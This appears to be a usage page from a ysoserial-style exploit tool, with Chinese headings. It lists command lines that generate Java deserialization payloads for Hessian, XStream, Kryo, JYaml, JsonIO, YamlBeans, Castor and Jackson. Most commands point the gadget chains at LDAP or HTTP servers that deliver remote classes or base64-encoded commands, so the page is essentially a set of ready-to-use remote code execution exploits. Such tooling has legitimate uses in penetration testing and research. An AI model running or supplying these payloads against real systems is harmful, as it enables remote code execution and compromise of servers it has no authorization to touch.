# 按格式归类的样例

## Hessian1

```bash
java -jar ysoserial-<version>.jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -he1
java -jar ysoserial-<version>.jar -y -g SpringPartiallyComparableAdvisorHolder -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -he1
```

## Hessian2

```bash
java -jar ysoserial-<version>.jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -he2
java -jar ysoserial-<version>.jar -y -g SpringPartiallyComparableAdvisorHolder -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -he2
```

## XStream

```bash
java -jar ysoserial-<version>.jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -xs
java -jar ysoserial-<version>.jar -y -g ImageIO -p /usr/bin/gedit -xs
```

## Kryo

```bash
java -jar ysoserial-<version>.jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -kryo
```

## JYaml

```bash
java -jar ysoserial-<version>.jar -y -g JdbcRowSet -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -jy
```

## JsonIO

```bash
java -jar ysoserial-<version>.jar -y -g XBean -p http://127.0.0.1:8080/ExecObject -js
java -jar ysoserial-<version>.jar -y -g Groovy -p /usr/bin/gedit -js
```

## YamlBeans

```bash
java -jar ysoserial-<version>.jar -y -g C3P0WrapperConnPool -p http://127.0.0.1:8000/exp -yb
```

## Castor

```bash
java -jar ysoserial-<version>.jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -ca
```

## Jackson

```bash
java -jar ysoserial-<version>.jar -y -g JdbcRowSet -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -jk
java -jar ysoserial-<version>.jar -y -g C3P0WrapperConnPool -p http://127.0.0.1:8000/exp -jk
```
